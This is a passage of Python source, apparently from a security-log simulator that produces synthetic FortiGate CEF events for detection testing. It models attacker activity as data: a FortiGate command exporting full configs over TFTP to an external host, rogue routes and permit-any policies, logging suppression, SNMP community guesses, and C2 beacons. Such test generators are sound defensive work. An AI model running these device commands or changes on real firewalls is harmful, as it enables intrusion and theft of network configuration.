        user_info = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
        if user_info:
            return (_simulate_new_admin_behavior(config, user_info["ip"], user_info["username"],
                                                 user_info.get("hostname"), session_context), display_name)
        return (_simulate_new_admin_behavior(config, "192.168.1.100", "unknown", None, session_context), display_name)

    if chosen == "server_outbound_http":
        return (_simulate_server_outbound_http(config), display_name)

    # --- Management plane ---
    if chosen == "mgmt_admin_unexpected_source":
        return (_simulate_mgmt_admin_unexpected_source(config, session_context), display_name)
    if chosen == "mgmt_config_route_change":
        return (_simulate_mgmt_config_route_change(config, session_context), display_name)
    if chosen == "mgmt_logging_suppressed":
        return (_simulate_mgmt_logging_suppressed(config, session_context,
                                                  backdate=_MGMT_BACKDATE.get("on", False)), display_name)
    if chosen == "mgmt_config_harvest":
        return (_simulate_mgmt_config_harvest(config, session_context), display_name)
    if chosen == "snmp_unexpected_source":
        return (_simulate_snmp_unexpected_source(config, session_context), display_name)

    # --- Generators that now return lists (DNS precursor + event) ---
    # Resolve user/IP for user-attributed generators
    user, src_ip, shost = "unknown", "192.168.1.100", None
    if session_context:
        user_info = get_random_user(session_context, preferred_device_type="workstation")
        if user_info:
            user   = user_info["username"]
            src_ip = user_info["ip"]
            shost  = user_info.get("hostname")
    else:
        umap = (forti_conf.get("user_ip_map") or config.get('shared_user_ip_map', {}))
        if umap:
            user, src_ip = random.choice(list(umap.items()))
            shost = _get_user_and_host_info(config, src_ip)[1]

    if chosen == "tor_connection":
        return (_simulate_tor_connection(config, src_ip, user, shost), display_name)
    if chosen == "large_upload":
        return (_simulate_large_upload(config, src_ip, user, shost), display_name)
    if chosen == "large_upload_nonstd_port":
        try:
            from modules.session_utils import to_nonstandard_https
        except ImportError:
            from session_utils import to_nonstandard_https
        return (to_nonstandard_https(_simulate_large_upload(config, src_ip, user, shost)),
                display_name)
    if chosen == "rare_external_rdp":
        return (_simulate_rare_external_rdp(config, src_ip, user, shost), display_name)
    if chosen == "smtp_large_exfil":
        return (_simulate_smtp_large_exfil(config, src_ip, user, shost), display_name)
    if chosen == "ftp_large_exfil":
        return (_simulate_ftp_large_exfil(config, src_ip, user, shost), display_name)
    if chosen == "large_download":
        return (_simulate_large_download(config, src_ip, user, shost), display_name)
    if chosen == "reverse_ssh_tunnel":
        return (_simulate_reverse_ssh_tunnel(config, src_ip, user, shost), display_name)

    # --- Single-event generators ---
    if chosen == "ips":
        return (_simulate_ips_attack(config), display_name)
    elif chosen == "dos_anomaly":
        return (_simulate_dos_anomaly(config), display_name)
    elif chosen == "dlp_block":
        return (_simulate_dlp_block(config, src_ip, user, shost), display_name)
    elif chosen == "antivirus":
        return (_simulate_antivirus(config, src_ip, user, shost), display_name)
    elif chosen == "webfilter_block":
        return (_simulate_webfilter_block(config, src_ip, user, shost), display_name)
    elif chosen == "waf_attack":
        return (_simulate_waf_attack(config, None, None, None), display_name)
    elif chosen == "rdp_lateral":
        return (_simulate_rdp_lateral(config, src_ip, user, shost, session_context), display_name)
    elif chosen == "app_control_block":
        return (_simulate_app_control_block(config, src_ip, user, shost), display_name)
    elif chosen == "rare_domain_communication":
        return (_simulate_rare_domain_communication(config, src_ip, user, shost), display_name)
    elif chosen == "torrent_client":
        return (_simulate_torrent_client(config, src_ip, user, shost), display_name)
    elif chosen == "port_sweep":
        return (_simulate_port_sweep(config, src_ip, user, shost), display_name)
    elif chosen == "dc_smb_outbound":
        return (_simulate_dc_smb_outbound(config, src_ip, user, shost), display_name)
    elif chosen == "new_ftp_server":
        return (_simulate_new_ftp_server(config, src_ip, user, shost), display_name)
    elif chosen == "rare_appid":
        return (_simulate_rare_appid(config, src_ip, user, shost), display_name)
    elif chosen == "abnormal_rdp_rare_host":
        return (_simulate_abnormal_rdp_rare_host(config, src_ip, user, shost), display_name)
    elif chosen == "rare_smtp_session":
        return (_simulate_rare_smtp_session(config, src_ip, user, shost), display_name)
    elif chosen == "smb_rare_file_transfer":
        return (_simulate_smb_rare_file_transfer(config, src_ip, user, shost), display_name)
    else:
        return (_simulate_ips_attack(config), display_name)


# Management plane
#
# FortiOS 7.4.4 log IDs (Log Message Reference, "Log ID definitions"):
#   0100032001 LOG_ID_ADMIN_LOGIN_SUCC     0100032002 LOG_ID_ADMIN_LOGIN_FAIL
#   0100032003 LOG_ID_ADMIN_LOGOUT         0100032143 LOG_ID_BACKUP_CONF_BY_SCP
#   0100044546 LOGID_EVENT_CONFIG_ATTR     0100044547 LOGID_EVENT_CONFIG_OBJATTR
#   0100044548 LOGID_EVENT_CONFIG_EXEC     0100029021 LOG_ID_EVENT_AUTH_SNMP_QUERY_FAILED
# The FortiGate modeling rule maps cfgpath -> xdm.target.resource.type, cfgattr ->
# .resource.name, cfgobj -> .resource.value; the admin is `user`, which Fortinet's CEF
# mapping carries as duser (as the existing admin_event does).

def _fgt_mgmt_event(config, logid, level, ts, fields):
    return _format_fortinet_cef(config, logid, "event", "system", level, {
        "_no_user_qualify": True,          # local admin accounts, not AD identities
        "FTNTFGTeventtime": int(ts * 1_000_000_000),
        **fields})


def _fgt_admin_session(config, user, src, actions, method="ssh", start=None,
                       failures=0, gap=(2, 25), devname=None):
    """failures x 32002 -> 32001 login -> config/exec events -> 32003 logout.
    actions: list of (logid, fields) built by _fgt_cfg_attr / _fgt_cfg_exec."""
    forti_conf = _get_config(config)
    dst = (forti_conf.get("management_ip", "10.0.30.14")
           if src.startswith(("10.", "172.", "192.168."))
           else forti_conf.get("vpn_gateway_ip", "203.0.113.20"))
    ui = f"{method}({src})"
    t = start or time.time() - (len(actions) + 3) * gap[1]
    base = {"duser": user, "src": src, "dst": dst, "FTNTFGTui": ui, "FTNTFGTmethod": method}
    if devname:   # a peer FortiGate: its own name and serial
        serial = forti_conf.get("serial_number", "FGVM08TM21000001")
        base["dvchost"] = devname
        base["deviceExternalId"] = serial[:-4] + hashlib.sha1(devname.encode()).hexdigest()[:4].upper()
    out = []
    for _ in range(failures):
        out.append(_fgt_mgmt_event(config, "0100032002", "alert", t, {
            **base, "act": "login", "outcome": "failed", "reason": "passwd_invalid",
            "FTNTFGTlogdesc": "Admin login failed",
            "msg": f"Administrator {user} login failed from {ui} because of invalid password"}))
        t += random.randint(2, 6)
    out.append(_fgt_mgmt_event(config, "0100032001", "information", t, {
        **base, "act": "login", "outcome": "success", "FTNTFGTlogdesc": "Admin login successful",
        "msg": f"Administrator {user} logged in successfully from {ui}"}))
    login_t = t
    for logid, f in actions:
        t += random.randint(*gap)
        out.append(_fgt_mgmt_event(config, logid, "information", t, {**base, **f}))
    t += random.randint(*gap)
    out.append(_fgt_mgmt_event(config, "0100032003", "information", t, {
        **base, "act": "logout", "outcome": "success", "FTNTFGTlogdesc": "Admin logout successful",
        "FTNTFGTduration": int(t - login_t),
        "msg": f"Administrator {user} timed out on {ui}" if random.random() < 0.2
               else f"Administrator {user} logged out from {ui}"}))
    return out


def _fgt_cfg_attr(path, attr, act="Edit", obj=None):
    f = {"act": act, "FTNTFGTcfgtid": random.randint(1000000, 9999999), "FTNTFGTcfgpath": path,
         "FTNTFGTcfgattr": attr}
    if obj is not None:
        f.update({"FTNTFGTcfgobj": str(obj), "FTNTFGTlogdesc": "Object attribute configured",
                  "msg": f"{act} {path} {obj}"})
        return ("0100044547", f)
    f.update({"FTNTFGTlogdesc": "Attribute configured", "msg": f"{act} {path}"})
    return ("0100044546", f)


def _fgt_cfg_exec(command):
    return ("0100044548", {"act": "Execute", "FTNTFGTcfgpath": "execute",
                           "FTNTFGTlogdesc": "Configuration executed", "msg": command})


_FGT_ROUTINE_CHANGES = [
    lambda n: _fgt_cfg_attr("firewall.address", f"subnet[10.0.10.{n} 255.255.255.255]",
                            act="Add", obj=f"SRV-WEB-{n}"),
    lambda n: _fgt_cfg_attr("firewall.policy", f"comments[CHG{n} patch window]", obj=str(n % 40 + 1)),
    lambda n: _fgt_cfg_attr("firewall.addrgrp", f"member[SRV-WEB-{n}]", obj="GRP-PATCH-SRV"),
]


def _simulate_mgmt_admin_session(config, session_context=None):
    """BENIGN: a network admin from the NOC jump host; one session in five changes
    something routine. Status checks leave only the login/logout pair, as on a real
    FortiGate (show/get commands are not logged)."""
    user, src = mgmt_plane.admin_user(config), mgmt_plane.admin_source(config)
    acts = []
    if random.random() < 0.2:
        n = random.randint(20, 240)
        acts = [random.choice(_FGT_ROUTINE_CHANGES)(n)]
    return _fgt_admin_session(config, user, src, acts, method=random.choice(["ssh", "https"]))


def _simulate_mgmt_config_backup(config, session_context=None):
    """BENIGN: the nightly backup job pulls the config over SCP."""
    host, acct = mgmt_plane.backup(config)
    return [_fgt_mgmt_event(config, "0100032143", "information", time.time(), {
        "duser": acct, "src": host, "dst": _get_config(config).get("management_ip", "10.0.30.14"),
        "FTNTFGTui": f"ssh({host})", "act": "backup", "outcome": "success",
        "FTNTFGTlogdesc": "Configuration backed up by SCP",
        "msg": f"System config file has been downloaded by user {acct} via SCP"})]


def _simulate_snmp_poll(config, session_context=None):
    """BENIGN: the monitoring poller reads SNMP from infrastructure behind the FortiGate."""
    poller = mgmt_plane.snmp_poller(config)
    dev = random.choice(mgmt_plane.network_devices(config))
    fields = _base_traffic_fields(config, poller, None, None, dev, None, "17", 161, "accept",
                                  duration_s=random.randint(0, 2))
    fields.update({"app": "SNMP", "FTNTFGTapp": "SNMP", "FTNTFGTappcat": "Network.Service",
                   "FTNTFGTservice": "SNMP", "out": random.randint(80, 300),
                   "in": random.randint(200, 1500), "msg": "SNMP poll"})
    return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields)


def _simulate_mgmt_admin_unexpected_source(config, session_context=None):
    """THREAT device-admin-from-unexpected-source (see cisco_asa for the pattern)."""
    src, kind = mgmt_plane.unexpected_source(config, session_context)
    user = mgmt_plane.admin_user(config)
    print(f"    - Fortinet Module simulating: admin login from unexpected source {src} ({kind})")
    return _fgt_admin_session(config, user, src, [], method=random.choice(["ssh", "https"]),
                              failures=random.randint(0, 2))


def _simulate_mgmt_config_route_change(config, session_context=None):
    """THREAT network-device-config-or-route-change: rogue static route, permit-any
    policy and an IPsec tunnel to an attacker-controlled peer."""
    src, kind = (mgmt_plane.unexpected_source(config, session_context)
                 if random.random() < 0.6 else (mgmt_plane.admin_source(config), "admin-subnet"))
    user, rogue = mgmt_plane.admin_user(config), rare_external_ip()
    wan = _get_config(config).get("interface_wan", "port1")
    print(f"    - Fortinet Module simulating: route/policy change via {rogue} from {src} ({kind})")
    acts = [
        _fgt_cfg_attr("router.static", f"gateway[{rogue}]dst[10.0.10.0 255.255.255.0]device[{wan}]",
                      act="Add", obj=str(random.randint(20, 90))),
        _fgt_cfg_attr("firewall.policy", "srcaddr[all]dstaddr[all]action[accept]service[ALL]",
                      act="Add", obj=str(random.randint(900, 990))),
        _fgt_cfg_attr("vpn.ipsec.phase1-interface", f"remote-gw[{rogue}]interface[{wan}]",
                      act="Add", obj="sync-tun"),
    ]
    return _fgt_admin_session(config, user, src, acts, method="ssh")


_FGT_SUPPRESS_KEY = "fortinet_fortigate"
_MGMT_BACKDATE = {"on": False}   # set by generate_log for an on-demand fire (harness)


def _fgt_logging_toggle(config, user, src, ts, enable):
    old, new = ("disable", "enable") if enable else ("enable", "disable")
    forti_conf = _get_config(config)
    return _fgt_mgmt_event(config, "0100044546", "information", ts, {
        "duser": user, "src": src, "dst": forti_conf.get("management_ip", "10.0.30.14"),
        "FTNTFGTui": f"ssh({src})", **_fgt_cfg_attr("log.syslogd.setting",
                                                     f"status[{old}->{new}]")[1]})


def _simulate_mgmt_logging_suppressed(config, session_context=None, backdate=False):
    """THREAT network-device-logging-suppressed-for-a-window: syslog forwarding set to
    disable, silence, then re-enabled (see cisco_asa for the window mechanics)."""
    user = mgmt_plane.admin_user(config)
    src, _ = (mgmt_plane.unexpected_source(config, session_context)
              if random.random() < 0.5 else (mgmt_plane.admin_source(config), "admin-subnet"))
    window = mgmt_plane.suppression_window_seconds()
    now = time.time()
    print(f"    - Fortinet Module simulating: logging suppressed by {user} from {src} for {window}s")
    start = now - window - 60 if backdate else now - 40
    off = _fgt_admin_session(config, user, src, [], method="ssh", start=start)[:-1]  # no logout yet
    off.append(_fgt_logging_toggle(config, user, src, start + 30, enable=False))
    if backdate:
        return off + [_fgt_logging_toggle(config, user, src, now, enable=True)]
    mgmt_plane.open_suppression(_FGT_SUPPRESS_KEY, window, user, src)
    return off


def _simulate_mgmt_config_harvest(config, session_context=None):
    """THREAT scripted-device-config-harvesting: one source, several FortiGates, a few
    seconds each, every session exporting the full config to an outside TFTP server."""
    src, kind = (mgmt_plane.unexpected_source(config, session_context)
                 if random.random() < 0.5 else (random.choice(mgmt_plane.conf(config)["jump_hosts"]), "jump-host"))
    user, drop = mgmt_plane.admin_user(config), rare_external_ip()
    devices = mgmt_plane.sibling_hostnames(_get_config(config).get("hostname", "FG-FW-01"),
                                           random.randint(3, 5))
    print(f"    - Fortinet Module simulating: config harvest of {len(devices)} devices from {src} ({kind})")
    t, out = time.time() - 75 * len(devices), []
    for dev in devices:
        out += _fgt_admin_session(config, user, src,
                                  [_fgt_cfg_exec(f"execute backup full-config tftp {dev.lower()}.conf {drop}")],
                                  method="ssh", start=t, gap=(1, 3), devname=dev)
        t += random.randint(15, 60)
    return out


def _simulate_snmp_unexpected_source(config, session_context=None):
    """THREAT snmp-from-unexpected-source: a workstation walks every network device on
    UDP/161, and its guesses at the FortiGate's own community string fail."""
    ui = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
    src, user, shost = (ui["ip"], ui["username"], ui.get("hostname")) if ui else ("192.168.1.100", None, None)
    print(f"    - Fortinet Module simulating: SNMP walk from {src}")
    t, out = time.time() - 60, []
    for dev in mgmt_plane.network_devices(config):
        f = _base_traffic_fields(config, src, shost, user, dev, None, "17", 161, "accept",
                                 duration_s=random.randint(0, 3))
        f.update({"app": "SNMP", "FTNTFGTapp": "SNMP", "FTNTFGTappcat": "Network.Service",
                  "FTNTFGTservice": "SNMP", "out": random.randint(60, 200),
                  "in": random.randint(800, 40000), "FTNTFGTeventtime": int(t * 1_000_000_000),
                  "msg": "SNMP request"})
        out.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", f))
        t += random.randint(1, 4)
    for community in ("public", "private", "cisco"):
        out.append(_fgt_mgmt_event(config, "0100029021", "warning", t, {
            "src": src, "dst": _get_config(config).get("management_ip", "10.0.30.14"),
            "dpt": 161, "act": "snmp-query", "outcome": "failed",
            "FTNTFGTlogdesc": "SNMP query failed",
            "msg": f"SNMP query failed from {src}: community '{community}' not configured"}))
        t += 1
    return out


# Scenario handler

def _generate_scenario_log(config, scenario):
    """Generates a specific CEF log for an orchestrator scenario."""
    print(f"    - Fortinet Module creating scenario log: {scenario.get('name', 'Unknown')}")
    user, shost  = _get_user_and_host_info(config, scenario.get("source_ip"))
    src_ip       = scenario.get("source_ip", "192.168.1.100")
    dst_ip       = scenario.get("dest_ip", _random_external_ip())
    dpt          = scenario.get("dest_port", 443)
    act          = scenario.get("action", "accept")
    domain       = scenario.get("dest_domain", dst_ip)
    log_type     = scenario.get("log_type", "traffic")

    fields = _base_traffic_fields(config, src_ip, shost, user, dst_ip, domain, "6", dpt, act)

    if log_type == "ips":
        fields.update({
            "FTNTFGTattack":    scenario.get("threat_name", "Scenario.Threat"),
            "FTNTFGTattackid":  str(random.randint(90000000, 99999999)),
            "FTNTFGTseverity":  "high",
            "FTNTFGTCRlevel":   "high",
            "msg":              f"Scenario IPS event: {scenario.get('threat_name', 'Scenario.Threat')}",
        })
        return _format_fortinet_cef(config, "0419016384", "utm", "ips", "alert", fields)
    elif log_type == "webfilter":
        fields.update({
            "hostname": domain,
            "cat":      str(random.choice(_URL_CAT_BLOCKED)),
            "msg":      f"Scenario webfilter event for {domain}",
        })
        return _format_fortinet_cef(config, "0201008192", "utm", "webfilter", "warning", fields)
    elif log_type == "large_egress":
        fields["out"] = random.randint(100 * 1024 * 1024, 500 * 1024 * 1024)
        fields["msg"] = f"Scenario large egress to {domain}"
        return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "warning", fields)
    else:  # traffic
        return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields)


# Main entry point

def generate_log(config, scenario=None, threat_level="Realistic", benign_only=False, context=None, scenario_event=None):
    """
    Main log generation function for Fortinet FortiGate.

    Returns a single log string OR a list of log strings (for multi-event scenarios).
    """
    global last_threat_event_time
    session_context = (context or {}).get("session_context")

    # Orchestrator scenario override
    if scenario:
        scenario_event = scenario if isinstance(scenario, str) else scenario.get("name", "")
        if scenario_event == "LARGE_EGRESS":
            _sctx = scenario if isinstance(scenario, dict) else {}
            return _simulate_large_upload(
                config,
                _sctx.get("src_ip") or random.choice(config.get("internal_servers", ["192.168.1.100"])),
                "svc_account", None,
                domain=_sctx.get("domain"), dst_ip=_sctx.get("dst_ip")
            )
        return _generate_scenario_log(config, scenario if isinstance(scenario, dict) else {})

    if scenario_event:
        ctx = context or {}
        if scenario_event == "server_outbound_http" and (ctx.get("src_ip") or ctx.get("dst_ip")):
            return (_simulate_server_outbound_http(config, ctx.get("src_ip"), ctx.get("dst_ip")),
                    _EVENT_DISPLAY_NAMES.get("server_outbound_http", "server_outbound_http"))
        if scenario_event == "LARGE_EGRESS":
            # The scenario's bulk exfil from its victim to its pinned destination: one
            # 300-700 MB session on a non-web port ("Large Upload (Generic)"). This branch was
            # missing, so the scenario path fell through to an unrelated IPS event.
            try:
                from modules.session_utils import scenario_exfil_shape, identity_for_ip
            except ImportError:  # pragma: no cover - script-style import
                from session_utils import scenario_exfil_shape, identity_for_ip
            src_ip = ctx.get('src_ip')
            user, shost = ctx.get('user'), ctx.get('hostname')
            if src_ip and not user:
                user, shost = identity_for_ip(session_context, src_ip)
            if not src_ip:
                ui = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
                src_ip, user, shost = (ui['ip'], ui['username'], ui['hostname']) if ui else ("192.168.1.100", None, None)
            port, size = scenario_exfil_shape(ctx)
            return (_simulate_large_upload(config, src_ip, user or "unknown", shost,
                                           domain=ctx.get('domain'), dst_ip=ctx.get('dst_ip'),
                                           dport=port, sent_bytes=size), "LARGE_EGRESS")
        if scenario_event == "C2_EGRESS":
            # Workstation → external C2 egress carrying the pinned box identity
            # (suser/shost/src), so it stitches to the endpoint case.
            print("    - Fortinet Module simulating: C2 egress (workstation -> external)")
            user  = ctx.get('user')
            src_ip = ctx.get('src_ip')
            shost = ctx.get('hostname')
            if not (user and src_ip):
                ui = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
                if ui:
                    user, src_ip, shost = user or ui['username'], src_ip or ui['ip'], shost or ui['hostname']
                else:
                    src_ip = src_ip or rand_ip_from_network(ip_network(random.choice(config.get('internal_networks', ['192.168.1.0/24']))))
            user = user or 'unknown'
            domain = ctx.get('domain') or f"sync-{random.randint(100,999)}.telemetry-cdn.net"
            dst_ip = ctx.get('dst_ip') or _random_external_ip()
            port   = int(ctx.get('port', 443))
            logs = []
            for _ in range(random.randint(10, 16)):     # beacon cadence
                fields = _base_traffic_fields(config, src_ip, shost, user, dst_ip, domain,
                                              "6", port, "accept", duration_s=random.randint(1, 30))
                fields.update({
                    "_no_user_qualify": True,   # keep the exact box user (bare) for the stitch
                    "app": "HTTPS",
                    "request": "/api/v1/checkin", "FTNTFGThttpmethod": "GET", "FTNTFGThttpcode": "200",
                    "requestClientApplication": random.choice(["python-requests/2.31.0", "Go-http-client/1.1", "curl/8.4.0"]),
                    "FTNTFGTapp": "HTTPS.BROWSER", "FTNTFGTappcat": "Web.Client",
                    "out": random.randint(200, 900), "in": random.randint(120, 400),
                    "msg": f"Recurring outbound to uncommon domain {domain}",
                })
                logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields))
            return logs
        # Named threat from dashboard — dispatch to the specific event
        _MGMT_BACKDATE["on"] = bool(ctx.get("mgmt_backdate"))
        try:
            return _generate_threat_log(config, session_context, forced_event=scenario_event,
                                        attacker_ip=ctx.get("src_ip"))
        finally:
            _MGMT_BACKDATE["on"] = False

    # Logging suppressed: silent until the window closes, then the same admin turns
    # syslog forwarding back on and logs out (_simulate_mgmt_logging_suppressed).
    _sup = mgmt_plane.suppression_state(_FGT_SUPPRESS_KEY)
    if _sup == "active":
        return None
    if _sup:
        now = time.time()
        forti_conf = _get_config(config)
        return [_fgt_logging_toggle(config, _sup["user"], _sup["src"], now, enable=True),
                _fgt_mgmt_event(config, "0100032003", "information", now + 3, {
                    "duser": _sup["user"], "src": _sup["src"],
                    "dst": forti_conf.get("management_ip", "10.0.30.14"),
                    "FTNTFGTui": f"ssh({_sup['src']})", "act": "logout", "outcome": "success",
                    "FTNTFGTlogdesc": "Admin logout successful",
                    "FTNTFGTduration": int(now - _sup["since"]),
                    "msg": f"Administrator {_sup['user']} logged out from ssh({_sup['src']})"})]
    if mgmt_plane.backup_due(_FGT_SUPPRESS_KEY):
        return _simulate_mgmt_config_backup(config, session_context)

    if benign_only:
        return _generate_benign_log(config, session_context)

    interval     = _get_threat_interval(threat_level, config)
    current_time = time.time()

    if threat_level == "Insane" and random.random() < 0.8:
        return _generate_threat_log(config, session_context)

    if interval > 0 and (current_time - last_threat_event_time) > interval:
        last_threat_event_time = current_time
        return _generate_threat_log(config, session_context)

    return _generate_benign_log(config, session_context)
